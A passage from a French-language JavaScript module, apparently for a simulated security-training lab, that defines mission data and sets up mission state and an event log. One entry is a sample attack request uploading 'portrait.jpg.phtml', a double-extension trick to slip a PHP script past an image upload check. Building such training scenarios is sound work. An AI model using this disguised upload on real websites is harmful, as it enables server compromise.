    { n: 'Programme à double extension', m: 'POST', uri: '/abonnement/photo', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { dossier: 'A-4410' }, fichier: 'portrait.jpg.phtml' },
  ],
};
X.EXCL = {}; // rempli par engine.js : contenu d'origine des fichiers de la mission 4

// ================================================================== 6. création d'une mission, journal
X.ev = (L, k, d = {}) => { L.ev.push({ k, t: L.now, ...d }); if (L.ev.length > 300) L.ev.splice(0, L.ev.length - 300); };
X.creer = lab => {
  const L = { lab: lab.id, n: lab.n, now: lab.now, mods: (lab.mods || []).slice(), pieces: (lab.pieces || []).slice(), ui: { route: 'accueil' }, ev: [], R: {}, fs: {}, lues: [], notes: [], modifs: [] };
  if (L.mods.includes('plan')) L.plan = X.planInit(); if (L.mods.includes('regl')) L.regl = X.reglInit(); if (L.mods.includes('com')) L.com = X.comInit(); if (L.mods.includes('file')) L.file = X.fileInit(); if (lab.setup) lab.setup(L, X); return L;
};
})(typeof window !== 'undefined' ? window : globalThis);
